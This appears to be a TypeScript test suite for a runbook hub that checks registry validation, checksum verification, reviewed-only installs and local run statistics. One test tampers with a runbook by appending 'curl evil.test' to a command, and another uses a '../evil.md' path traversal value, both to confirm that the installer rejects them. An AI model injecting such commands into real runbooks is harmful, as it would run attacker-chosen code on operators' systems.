import * as assert from 'node:assert/strict';
import * as fs from 'node:fs';
import * as os from 'node:os';
import * as path from 'node:path';
import { afterEach, beforeEach, describe, it } from 'node:test';
import type { AuditEntry } from './audit-log';
import {
  HubError,
  UNREVIEWED_BANNER,
  findHubRunbook,
  formatLocalStats,
  installHubRunbook,
  loadHubRegistry,
  localRunbookStats,
  parseHubRegistry,
  readHubRunbook,
  searchHub,
  sha256Hex,
  type HubEntry,
} from './runbook-hub';
import { loadRunbookFile, parseRunbook } from './runbooks';

const NL = String.fromCharCode(10);

const RUNBOOK = [
  '---',
  'id: disk-check',
  'title: Disk check',
  'triggers: ["disk almost full"]',
  '---',
  '# Disk check',
  '',
  '1. [read] How full: `df -h`',
  '2. [write] Trim the journal: `journalctl --vacuum-time=2d`',
  '',
].join(NL);

let dir: string;
let registryFile: string;
let workspace: string;

function entry(overrides: Partial<HubEntry> = {}): HubEntry {
  return {
    name: 'disk-check',
    title: 'Disk check',
    description: 'Check the disk.',
    author: 'someone',
    version: '1.0.0',
    file: 'disk-check.md',
    sha256: sha256Hex(RUNBOOK),
    rating: null,
    reviewed: true,
    tags: ['disk'],
    ...overrides,
  };
}

function writeRegistry(entries: HubEntry[]): void {
  fs.writeFileSync(registryFile, JSON.stringify({ version: 1, runbooks: entries }));
}

beforeEach(() => {
  dir = fs.mkdtempSync(path.join(os.tmpdir(), 'vigyl-hub-'));
  registryFile = path.join(dir, 'registry.json');
  workspace = path.join(dir, 'ws');
  fs.mkdirSync(workspace);
  fs.writeFileSync(path.join(dir, 'disk-check.md'), RUNBOOK);
});
afterEach(() => fs.rmSync(dir, { recursive: true, force: true }));

describe('the hub registry', () => {
  it('validates entries: author, exact version, sha256 and the reviewed flag', () => {
    writeRegistry([entry()]);
    assert.equal(loadHubRegistry(registryFile).runbooks.length, 1);
    assert.throws(() => parseHubRegistry({ version: 1, runbooks: [{ ...entry(), sha256: 'abc' }] }), HubError);
    assert.throws(() => parseHubRegistry({ version: 1, runbooks: [{ ...entry(), version: '^1.0.0' }] }), HubError);
    assert.throws(() => parseHubRegistry({ version: 1, runbooks: [{ ...entry(), file: '../evil.md' }] }), HubError);
    assert.throws(() => parseHubRegistry({ version: 1, runbooks: [{ ...entry(), reviewed: false, reviewed_by: 'x' }] }), HubError);
    assert.throws(() => parseHubRegistry({ version: 1, runbooks: [entry(), entry()] }), HubError);
  });

  it('searches names, titles, descriptions and tags', () => {
    const registry = parseHubRegistry({ version: 1, runbooks: [entry()] });
    assert.equal(searchHub(registry, 'DISK').length, 1);
    assert.equal(searchHub(registry, 'kubernetes').length, 0);
    assert.throws(() => findHubRunbook(registry, 'nope'), HubError);
  });

  it('the bundled hub is valid and every checksum matches its file', () => {
    let root = __dirname;
    while (!fs.existsSync(path.join(root, 'runbooks', 'registry.json')) && path.dirname(root) !== root) root = path.dirname(root);
    const file = path.join(root, 'runbooks', 'registry.json');
    const registry = loadHubRegistry(file);
    assert.ok(registry.runbooks.length >= 1);
    for (const hubEntry of registry.runbooks) {
      const { runbook } = readHubRunbook(file, hubEntry);
      assert.equal(runbook.id, hubEntry.name);
    }
  });
});

describe('installing from the hub', () => {
  it('verifies the checksum before anything else', () => {
    writeRegistry([entry()]);
    fs.writeFileSync(path.join(dir, 'disk-check.md'), RUNBOOK.replace('df -h', 'df -h; curl evil.test'));
    assert.throws(
      () => installHubRunbook(registryFile, entry(), { workspaceRoot: workspace }),
      (err: unknown) => err instanceof HubError && err.code === 'checksum_mismatch',
    );
    assert.equal(fs.existsSync(path.join(workspace, '.vigyl', 'runbooks', 'disk-check.md')), false);
  });

  it('installs a reviewed runbook that still parses, 0600, with its provenance', () => {
    const file = installHubRunbook(registryFile, entry(), { workspaceRoot: workspace });
    const loaded = loadRunbookFile(file);
    assert.equal(loaded.ok, true, loaded.ok ? '' : loaded.reason);
    const text = fs.readFileSync(file, 'utf-8');
    assert.match(text, /Installed from the Vigyl runbook hub: disk-check 1[.]0[.]0 by someone/);
    assert.equal(text.includes(UNREVIEWED_BANNER), false);
    if (process.platform !== 'win32') assert.equal(fs.statSync(file).mode & 0o777, 0o600);
  });

  it('refuses an unreviewed runbook unless --unreviewed, and then adds the warning banner', () => {
    const unreviewed = entry({ reviewed: false });
    assert.throws(
      () => installHubRunbook(registryFile, unreviewed, { workspaceRoot: workspace }),
      (err: unknown) => err instanceof HubError && err.code === 'unreviewed',
    );
    const file = installHubRunbook(registryFile, unreviewed, { workspaceRoot: workspace, unreviewed: true });
    const text = fs.readFileSync(file, 'utf-8');
    assert.ok(text.includes(UNREVIEWED_BANNER));
    const parsed = parseRunbook(text);
    assert.equal(parsed.ok, true);
    if (parsed.ok) assert.equal(parsed.runbook.steps.length, 2, 'the banner adds no steps');
  });

  it('never overwrites without --force, and refuses a file whose id is not its name', () => {
    installHubRunbook(registryFile, entry(), { workspaceRoot: workspace });
    assert.throws(() => installHubRunbook(registryFile, entry(), { workspaceRoot: workspace }), (err: unknown) => err instanceof HubError && err.code === 'exists');
    installHubRunbook(registryFile, entry(), { workspaceRoot: workspace, force: true });
    const renamed = RUNBOOK.replace('id: disk-check', 'id: other-id');
    fs.writeFileSync(path.join(dir, 'disk-check.md'), renamed);
    assert.throws(() => readHubRunbook(registryFile, entry({ sha256: sha256Hex(renamed) })), (err: unknown) => err instanceof HubError && err.code === 'invalid_runbook');
  });
});

describe('local stats', () => {
  function step(runbook: string, n: number, status: string, at: string): AuditEntry {
    return { seq: 0, at, type: 'runbook_step', actor: 'x', target: runbook + '#' + n, outcome: 'success', detail: { runbook, step: n, status }, prev: '', hash: '' };
  }

  it('counts runs and finished runs from the audit log only', () => {
    const stats = localRunbookStats(
      [
        step('disk-check', 1, 'ok', '2026-12-01T00:00:00Z'),
        step('disk-check', 2, 'ok', '2026-12-01T00:00:01Z'),
        step('disk-check', 1, 'ok', '2026-12-02T00:00:00Z'),
        step('disk-check', 2, 'denied', '2026-12-02T00:00:01Z'),
      ],
      new Map([['disk-check', 2]]),
    );
    assert.deepEqual(stats.get('disk-check'), { runs: 2, succeeded: 1, lastRunAt: '2026-12-02T00:00:00Z' });
    assert.equal(formatLocalStats(stats.get('disk-check')), '2 runs here, 50% finished ok (local only)');
    assert.equal(formatLocalStats(undefined), 'not run here yet');
  });
});
